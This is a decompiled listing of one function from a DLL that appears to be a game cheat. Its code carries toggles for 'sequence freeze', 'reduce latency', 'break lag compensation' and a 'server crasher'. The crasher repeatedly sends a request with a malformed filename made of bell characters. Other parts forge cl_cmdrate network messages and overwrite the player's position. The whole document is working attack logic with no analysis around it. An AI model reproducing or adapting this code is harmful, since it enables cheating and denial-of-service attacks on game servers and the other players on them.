// RVA 0x2F9D60  EA 0x1E5DCEF9D60  size 3752
// name sub_1E5DCEF9D60
// engine ida-pro-9.3 / hexrays
// image bootstrap-b1.dll sha256 0c24f933a1ff93e7b12cb24ddfc1c8d6bb7b6ce6b6ac60031ebc65e5847b6d1e

__int64 sub_1E5DCEF9D60()
{
  const char *v0; // rsi
  unsigned int v1; // eax
  __int64 v2; // r15
  __int64 result; // rax
  _DWORD *v4; // r14
  bool v5; // bl
  int v6; // r12d
  void *v7; // rcx
  float v8; // xmm7_4
  __int64 v9; // rax
  int v10; // xmm0_4
  float v11; // xmm2_4
  int v12; // xmm3_4
  __int64 v13; // xmm6_8
  int v14; // ebx
  __int64 v15; // rax
  void *v16; // rcx
  int v17; // edi
  char v18; // bl
  void *v19; // rcx
  int v20; // r13d
  void *v21; // rcx
  int v22; // ecx
  int *v23; // rbx
  int v24; // r11d
  int v25; // r10d
  const char *v26; // r12
  int v27; // edx
  int *v28; // rbx
  int v29; // r11d
  int v30; // r10d
  __int64 *v31; // rax
  char *v32; // rdi
  __int64 v33; // r8
  _BYTE *v34; // rbx
  int v35; // edx
  void *v36; // rcx
  const char *v37; // rsi
  const char *v38; // rbx
  int v39; // edx
  __int64 *v40; // rax
  char *v41; // rdi
  _BYTE *v42; // rbx
  int v43; // edx
  __int64 v44; // r8
  bool v45; // bl
  void *v46; // rcx
  int v47; // esi
  __int64 v48; // rax
  float v49; // xmm6_4
  __int64 v50; // rcx
  char v51; // bl
  int v52; // edi
  float v53; // xmm6_4
  double v54; // xmm0_8
  int v55; // ebx
  int v56; // edi
  void *v57; // rcx
  int *v58; // rcx
  int *v59; // rax
  char v60; // bl
  void *v61; // rcx
  int v62; // ebx
  void *v63; // rcx
  __int64 v64; // rbx
  __int64 v65; // rax
  __int128 v66; // [rsp+38h] [rbp-D0h] BYREF
  __m128i v67; // [rsp+48h] [rbp-C0h]
  void **v68; // [rsp+58h] [rbp-B0h] BYREF
  __int64 v69; // [rsp+60h] [rbp-A8h]
  __int64 v70; // [rsp+68h] [rbp-A0h]
  _BYTE *v71; // [rsp+78h] [rbp-90h] BYREF
  int v72; // [rsp+80h] [rbp-88h]
  __int64 v73; // [rsp+84h] [rbp-84h]
  __int16 v74; // [rsp+8Ch] [rbp-7Ch]
  __int64 v75; // [rsp+90h] [rbp-78h]
  int v76; // [rsp+98h] [rbp-70h]
  __int128 v77; // [rsp+A8h] [rbp-60h] BYREF
  __m128i v78; // [rsp+B8h] [rbp-50h]
  _BYTE v79[16]; // [rsp+C8h] [rbp-40h] BYREF
  __int64 v80; // [rsp+D8h] [rbp-30h] BYREF
  __int128 v81; // [rsp+E8h] [rbp-20h] BYREF
  __m128i si128; // [rsp+F8h] [rbp-10h]
  _BYTE v83[1056]; // [rsp+108h] [rbp+0h] BYREF
  int v84; // [rsp+568h] [rbp+460h] BYREF
  int v85; // [rsp+570h] [rbp+468h] BYREF
  int v86; // [rsp+578h] [rbp+470h] BYREF

  v0 = nullptr;
  v84 = 0;
  v1 = (*(__int64 (__fastcall **)(__int64))(*(_QWORD *)qword_1E5DD3EA8A8 + 96LL))(qword_1E5DD3EA8A8);
  v2 = (*(__int64 (__fastcall **)(__int64, _QWORD))(*(_QWORD *)qword_1E5DD3EA8A0 + 24LL))(qword_1E5DD3EA8A0, v1);
  result = (*(__int64 (__fastcall **)(__int64))(*(_QWORD *)qword_1E5DD3EA8A8 + 576LL))(qword_1E5DD3EA8A8);
  v4 = (_DWORD *)result;
  if ( !result || !v2 )
  {
    dword_1E5DD2FA188 = -1;
    return result;
  }
  v81 = 0;
  *(_QWORD *)&v81 = sub_1E5DCC108E0(0x20u);
  si128 = _mm_load_si128((const __m128i *)&xmmword_1E5DD2839C0);
  strcpy((char *)v81, "exploits_seq_freeze");
  v84 = 1;
  v5 = false;
  if ( *(_BYTE *)(*(_QWORD *)sub_1E5DCC10600((__int64)&qword_1E5DD76E200, (__int64)v79, &v81) + 48LL) )
  {
    v66 = 0;
    *(_QWORD *)&v66 = sub_1E5DCC108E0(0x20u);
    v67.m128i_i64[0] = 23;
    v67.m128i_i64[1] = 31;
    strcpy((char *)v66, "exploits_seq_freeze_key");
    if ( sub_1E5DCC065E0(&v66, 0) )
      v5 = true;
  }
  v6 = 0;
  v84 = 0;
  if ( si128.m128i_i64[1] > 0xFuLL )
  {
    v7 = (void *)v81;
    if ( (unsigned __int64)(si128.m128i_i64[1] + 1) >= 0x1000 )
    {
      v7 = *(void **)(v81 - 8);
      if ( (unsigned __int64)(v81 - (_QWORD)v7 - 8) > 0x1F )
      {
        sub_1E5DD0C2024(0, 0, 0, 0, 0);
        __debugbreak();
      }
    }
    sub_1E5DD09C290(v7);
  }
  si128 = _mm_load_si128((const __m128i *)&xmmword_1E5DD283890);
  LOBYTE(v81) = 0;
  v8 = 0.0;
  if ( v5 )
  {
    if ( dword_1E5DD77F2D0 > *(_DWORD *)(*((_QWORD *)NtCurrentTeb()->ThreadLocalStoragePointer + (unsigned int)TlsIndex)
                                       + 16LL) )
    {
      sub_1E5DD09BE68(&dword_1E5DD77F2D0);
      if ( dword_1E5DD77F2D0 == -1 )
      {
        v65 = sub_1E5DCC06CB0(v2, (__int64)"m_vecOrigin");
        if ( v65 )
        {
          qword_1E5DD77F2D8 = *(_QWORD *)(v65 + v2);
          dword_1E5DD77F2E0 = *(_DWORD *)(v65 + v2 + 8);
        }
        else
        {
          qword_1E5DD77F2D8 = 0;
          dword_1E5DD77F2E0 = 0;
        }
        sub_1E5DD09BDFC(&dword_1E5DD77F2D0);
      }
    }
    v9 = sub_1E5DCC06CB0(v2, (__int64)"m_vecOrigin");
    if ( v9 )
    {
      v12 = *(_DWORD *)(v9 + v2 + 8);
      v11 = _mm_shuffle_ps((__m128)*(unsigned __int64 *)(v9 + v2), (__m128)*(unsigned __int64 *)(v9 + v2), 85).m128_f32[0];
      v80 = *(_QWORD *)(v9 + v2);
      v10 = v80;
    }
    else
    {
      v10 = 0;
      v11 = 0.0;
      v12 = 0;
    }
    LODWORD(qword_1E5DD77F2D8) = v10;
    *((float *)&qword_1E5DD77F2D8 + 1) = v11;
    dword_1E5DD77F2E0 = v12;
    if ( dword_1E5DD76C864 != v4[3] )
    {
      v13 = qword_1E5DD77F2D8;
      v14 = dword_1E5DD77F2E0;
      v15 = sub_1E5DCC06CB0(v2, (__int64)"m_vecOrigin");
      if ( v15 )
      {
        *(_QWORD *)(v15 + v2) = v13;
        *(_DWORD *)(v15 + v2 + 8) = v14;
      }
    }
    dword_1E5DD76C864 = v4[3] + 1;
    v77 = 0;
    v78 = 0;
    *(_QWORD *)&v77 = sub_1E5DCC108E0(0x20u);
    v78 = _mm_load_si128((const __m128i *)&xmmword_1E5DD283A00);
    strcpy((char *)v77, "exploits_seq_freeze_amt");
    v4[3] += *(_DWORD *)(*(_QWORD *)sub_1E5DCC10150((__int64)&qword_1E5DD76CA70, (__int64)&v80, &v77) + 48LL);
    if ( v78.m128i_i64[1] > 0xFuLL )
    {
      v16 = (void *)v77;
      if ( (unsigned __int64)(v78.m128i_i64[1] + 1) >= 0x1000 )
      {
        v16 = *(void **)(v77 - 8);
        if ( (unsigned __int64)(v77 - (_QWORD)v16 - 8) > 0x1F )
        {
          sub_1E5DD0C2024(0, 0, 0, 0, 0);
          __debugbreak();
        }
      }
      sub_1E5DD09C290(v16);
    }
    v78 = _mm_load_si128((const __m128i *)&xmmword_1E5DD283890);
    LOBYTE(v77) = 0;
  }
  if ( !qword_1E5DD76C858 )
  {
    result = (*(__int64 (__fastcall **)(__int64, const char *))(*(_QWORD *)qword_1E5DD3EA888 + 136LL))(
               qword_1E5DD3EA888,
               "cl_cmdrate");
    qword_1E5DD76C858 = result;
    return result;
  }
  v17 = *(_DWORD *)(qword_1E5DD76C858 + 88) ^ qword_1E5DD76C858;
  v66 = 0;
  v67 = 0;
  *(_QWORD *)&v66 = sub_1E5DCC108E0(0x20u);
  v67 = _mm_load_si128((const __m128i *)&xmmword_1E5DD2839C0);
  strcpy((char *)v66, "misc_reduce_latency");
  v18 = *(_BYTE *)(*(_QWORD *)sub_1E5DCC10600((__int64)&qword_1E5DD76E200, (__int64)v79, &v66) + 48LL);
  if ( v67.m128i_i64[1] > 0xFuLL )
  {
    v19 = (void *)v66;
    if ( (unsigned __int64)(v67.m128i_i64[1] + 1) >= 0x1000 )
    {
      v19 = *(void **)(v66 - 8);
      if ( (unsigned __int64)(v66 - (_QWORD)v19 - 8) > 0x1F )
      {
        sub_1E5DD0C2024(0, 0, 0, 0, 0);
        __debugbreak();
      }
    }
    sub_1E5DD09C290(v19);
  }
  if ( v18 )
  {
    byte_1E5DD76C854 = 1;
    v66 = 0;
    v67 = 0;
    *(_QWORD *)&v66 = sub_1E5DCC108E0(0x20u);
    v67 = _mm_load_si128((const __m128i *)&xmmword_1E5DD283A00);
    strcpy((char *)v66, "misc_reduce_latency_amt");
    result = sub_1E5DCC10150((__int64)&qword_1E5DD76CA70, (__int64)v79, &v66);
    v20 = *(_DWORD *)(*(_QWORD *)result + 48LL);
    if ( v67.m128i_i64[1] > 0xFuLL )
    {
      v21 = (void *)v66;
      if ( (unsigned __int64)(v67.m128i_i64[1] + 1) >= 0x1000 )
      {
        v21 = *(void **)(v66 - 8);
        if ( (unsigned __int64)(v66 - (_QWORD)v21 - 8) > 0x1F )
        {
          sub_1E5DD0C2024(0, 0, 0, 0, 0);
          goto LABEL_122;
        }
      }
      result = sub_1E5DD09C290(v21);
    }
    if ( v20 == dword_1E5DD2FA188 )
      return result;
    dword_1E5DD2FA188 = v20;
    LOBYTE(v69) = 1;
    v70 = 0;
    v68 = &NetMessageWriteable::`vftable';
    v74 = 256;
    v75 = 0;
    v76 = 5;
    v71 = v83;
    v72 = 1024;
    v73 = 0x2000;
    sub_1E5DCC15570((__int64)&v71, 5, 6u);
    v22 = HIDWORD(v73);
    if ( (unsigned int)(v73 - HIDWORD(v73)) >= 8 )
    {
      HIDWORD(v73) += 8;
      v23 = (int *)&v71[4 * (v22 >> 5)];
      v24 = __ROL4__(1, v22 & 0x1F);
      v25 = *v23;
      v23[(0x7Fu >> (31 - (v22 & 0x1F))) & 1] ^= (0x7Fu >> (31 - (v22 & 0x1F)))
                                               & (v24
                                                ^ v23[(0x7Fu >> (31 - (v22 & 0x1F))) & 1]);
      *v23 = v25 ^ (255 << (v22 & 0x1F)) & (v24 ^ v25);
      v22 = HIDWORD(v73);
    }
    v0 = "cl_cmdrate";
    do
    {
      v26 = v0;
      v27 = *v0++;
      if ( (unsigned int)(v73 - v22) >= 8 )
      {
        HIDWORD(v73) = v22 + 8;
        v28 = (int *)&v71[4 * (v22 >> 5)];
        v29 = __ROL4__(v27, v22 & 0x1F);
        v30 = *v28;
        v28[(0x7Fu >> (31 - (v22 & 0x1F))) & 1] ^= (0x7Fu >> (31 - (v22 & 0x1F)))
                                                 & (v28[(0x7Fu >> (31 - (v22 & 0x1F))) & 1]
                                                  ^ v29);
        *v28 = v30 ^ (255 << (v22 & 0x1F)) & (v29 ^ v30);
        v22 = HIDWORD(v73);
      }
    }
    while ( *v26 );
    v31 = sub_1E5DCC17160((__int64 *)&v66, v20);
    v32 = (char *)v31;
    if ( (unsigned __int64)v31[3] > 0xF )
      v32 = (char *)*v31;
    if ( v32 )
    {
      do
      {
        v34 = v32;
        v35 = *v32++;
        sub_1E5DCC15570((__int64)&v71, v35, 8u);
      }
      while ( *v34 );
    }
    else
    {
      sub_1E5DCC15570((__int64)&v71, 0, 8u);
    }
    if ( v67.m128i_i64[1] <= 0xFuLL )
      goto LABEL_51;
    v36 = (void *)v66;
    if ( (unsigned __int64)(v67.m128i_i64[1] + 1) < 0x1000
      || (v36 = *(void **)(v66 - 8), (unsigned __int64)(v66 - (_QWORD)v36 - 8) <= 0x1F) )
    {
      sub_1E5DD09C290(v36);
LABEL_51:
      LOBYTE(v33) = 1;
      (*(void (__fastcall **)(_DWORD *, void ***, __int64, _QWORD))(*(_QWORD *)v4 + 320LL))(v4, &v68, v33, 0);
      v6 = v84;
LABEL_62:
      v0 = nullptr;
      goto LABEL_63;
    }
LABEL_122:
    sub_1E5DD0C2024(0, 0, 0, 0, 0);
    goto LABEL_123;
  }
  if ( byte_1E5DD76C854 && dword_1E5DD2FA188 != v17 )
  {
    dword_1E5DD2FA188 = v17;
    LOBYTE(v69) = 1;
    v70 = 0;
    v68 = &NetMessageWriteable::`vftable';
    v74 = 256;
    v75 = 0;
    v76 = 5;
    v71 = v83;
    v72 = 1024;
    v73 = 0x2000;
    sub_1E5DCC15570((__int64)&v71, 5, 6u);
    sub_1E5DCC15570((__int64)&v71, 1, 8u);
    v37 = "cl_cmdrate";
    do
    {
      v38 = v37;
      v39 = *v37++;
      sub_1E5DCC15570((__int64)&v71, v39, 8u);
    }
    while ( *v38 );
    v40 = sub_1E5DCC17160((__int64 *)&v66, v17);
    v41 = (char *)v40;
    if ( (unsigned __int64)v40[3] > 0xF )
      v41 = (char *)*v40;
    if ( v41 )
    {
      do
      {
        v42 = v41;
        v43 = *v41++;
        sub_1E5DCC15570((__int64)&v71, v43, 8u);
      }
      while ( *v42 );
    }
    else
    {
      sub_1E5DCC15570((__int64)&v71, 0, 8u);
    }
    sub_1E5DCC10CE0((__int64)&v66);
    LOBYTE(v44) = 1;
    (*(void (__fastcall **)(_DWORD *, void ***, __int64, _QWORD))(*(_QWORD *)v4 + 320LL))(v4, &v68, v44, 0);
    byte_1E5DD76C854 = 0;
    goto LABEL_62;
  }
LABEL_63:
  v66 = 0;
  v67 = 0u;
  *(_QWORD *)&v66 = sub_1E5DCC108E0(0x20u);
  v67.m128i_i64[0] = 20;
  v67.m128i_i64[1] = 31;
  strcpy((char *)v66, "exploits_breaklc_key");
  v45 = false;
  if ( sub_1E5DCC065E0(&v66, 0) )
  {
    v77 = 0;
    v78 = 0;
    *(_QWORD *)&v77 = sub_1E5DCC108E0(0x20u);
    v78 = _mm_load_si128((const __m128i *)&xmmword_1E5DD283990);
    strcpy((char *)v77, "exploit_break_lc");
    v6 = 2;
    v84 = 2;
    if ( *(_BYTE *)(*(_QWORD *)sub_1E5DCC10600((__int64)&qword_1E5DD76E200, (__int64)v79, &v77) + 48LL) )
      v45 = true;
  }
  if ( (v6 & 2) == 0 )
    goto LABEL_73;
  v6 &= ~2u;
  if ( v78.m128i_i64[1] > 0xFuLL )
  {
    v46 = (void *)v77;
    if ( (unsigned __int64)(v78.m128i_i64[1] + 1) < 0x1000
      || (v46 = *(void **)(v77 - 8), (unsigned __int64)(v77 - (_QWORD)v46 - 8) <= 0x1F) )
    {
      sub_1E5DD09C290(v46);
      goto LABEL_72;
    }
LABEL_123:
    sub_1E5DD0C2024(0, 0, 0, 0, v0);
    __debugbreak();
  }
LABEL_72:
  v78 = _mm_load_si128((const __m128i *)&xmmword_1E5DD283890);
  LOBYTE(v77) = 0;
LABEL_73:
  if ( v45 )
  {
    v47 = *(_DWORD *)(qword_1E5DD3EA7E0 + 1408);
    v48 = sub_1E5DCC06CB0(v2, (__int64)"m_vecVelocity[0]");
    if ( v48 )
    {
      v49 = _mm_shuffle_ps((__m128)*(unsigned __int64 *)(v48 + v2), (__m128)*(unsigned __int64 *)(v48 + v2), 85).m128_f32[0];
      v80 = *(_QWORD *)(v48 + v2);
      v8 = *(float *)&v80;
    }
    else
    {
      v49 = 0.0;
    }
    v51 = sub_1E5DCC07430(v2);
    v52 = 0;
    v53 = (float)(v49 * v49) + (float)(v8 * v8);
    if ( v53 < 0.0 )
      v54 = sub_1E5DD1695E0(v50);
    else
      *(float *)&v54 = fsqrt(v53);
    if ( *(float *)&v54 > 72.0 )
      v52 = 4 * ((v51 & 1) == 0) + 1;
    v55 = v52 + 1;
    v66 = 0;
    v67 = 0;
    *(_QWORD *)&v66 = sub_1E5DCC108E0(0x20u);
    v67 = _mm_load_si128((const __m128i *)&xmmword_1E5DD2839F0);
    strcpy((char *)v66, "exploit_break_lc_ticks");
    v56 = *(_DWORD *)(*(_QWORD *)sub_1E5DCC10150((__int64)&qword_1E5DD76CA70, (__int64)v79, &v66) + 48LL);
    if ( v67.m128i_i64[1] > 0xFuLL )
    {
      v57 = (void *)v66;
      if ( (unsigned __int64)(v67.m128i_i64[1] + 1) >= 0x1000 )
      {
        v57 = *(void **)(v66 - 8);
        if ( (unsigned __int64)(v66 - (_QWORD)v57 - 8) > 0x1F )
        {
          sub_1E5DD0C2024(0, 0, 0, 0, 0);
          __debugbreak();
        }
      }
      sub_1E5DD09C290(v57);
    }
    if ( v55 > v56 )
      v55 = 0;
    v85 = v55;
    if ( v55 > v47 )
    {
      v86 = 4;
      v84 = 1;
      v58 = &v84;
      if ( v55 >= 1 )
        v58 = &v85;
      v59 = &v86;
      if ( v55 <= 4 )
        v59 = v58;
      v55 = *v59;
    }
    if ( v55 > 0 )
    {
      *(_BYTE *)qword_1E5DD3EA7E8 = 1;
      v66 = 0;
      v67 = 0;
      *(_QWORD *)&v66 = sub_1E5DCC108E0(0x20u);
      v67 = _mm_load_si128((const __m128i *)&xmmword_1E5DD2839F0);
      strcpy((char *)v66, "exploit_break_lc_ticks");
      v84 = v6 | 4;
      dword_1E5DD40A9AC = *(_DWORD *)(*(_QWORD *)sub_1E5DCC10150((__int64)&qword_1E5DD76CA70, (__int64)v79, &v66) + 48LL);
      if ( v67.m128i_i64[1] > 0xFuLL )
        sub_1E5DCC11830((__int64)&v66, (void *)v66, v67.m128i_i64[1]);
    }
  }
  v66 = 0;
  v67 = 0;
  *(_QWORD *)&v66 = sub_1E5DCC108E0(0x20u);
  v67 = _mm_load_si128((const __m128i *)&xmmword_1E5DD283A00);
  strcpy((char *)v66, "exploits_server_crasher");
  result = sub_1E5DCC10600((__int64)&qword_1E5DD76E200, (__int64)v79, &v66);
  v60 = *(_BYTE *)(*(_QWORD *)result + 48LL);
  if ( v67.m128i_i64[1] > 0xFuLL )
  {
    v61 = (void *)v66;
    if ( (unsigned __int64)(v67.m128i_i64[1] + 1) >= 0x1000 )
    {
      v61 = *(void **)(v66 - 8);
      if ( (unsigned __int64)(v66 - (_QWORD)v61 - 8) > 0x1F )
      {
        sub_1E5DD0C2024(0, 0, 0, 0, 0);
        JUMPOUT(0x1E5DCEFAC07LL);
      }
    }
    result = sub_1E5DD09C290(v61);
  }
  if ( v60 )
  {
    v66 = 0;
    v67 = 0;
    *(_QWORD *)&v66 = sub_1E5DCC108E0(0x20u);
    v67 = _mm_load_si128((const __m128i *)&xmmword_1E5DD283A70);
    strcpy((char *)v66, "exploits_server_crasher_method");
    result = sub_1E5DCC10150((__int64)&qword_1E5DD76CA70, (__int64)v79, &v66);
    v62 = *(_DWORD *)(*(_QWORD *)result + 48LL);
    if ( v67.m128i_i64[1] > 0xFuLL )
    {
      v63 = (void *)v66;
      if ( (unsigned __int64)(v67.m128i_i64[1] + 1) >= 0x1000 )
      {
        v63 = *(void **)(v66 - 8);
        if ( (unsigned __int64)(v66 - (_QWORD)v63 - 8) > 0x1F )
        {
          sub_1E5DD0C2024(0, 0, 0, 0, 0);
          __debugbreak();
        }
      }
      result = sub_1E5DD09C290(v63);
    }
    if ( v62 )
    {
      v64 = 19;
      do
      {
        result = (*(__int64 (__fastcall **)(_DWORD *, const char *, _QWORD))(*(_QWORD *)v4 + 496LL))(
                   v4,
                   "\a\a\a\a\a\a\a\a\a\a\a\a\a\a\a\a\a.txt",
                   0);
        --v64;
      }
      while ( v64 );
    }
  }
  return result;
}

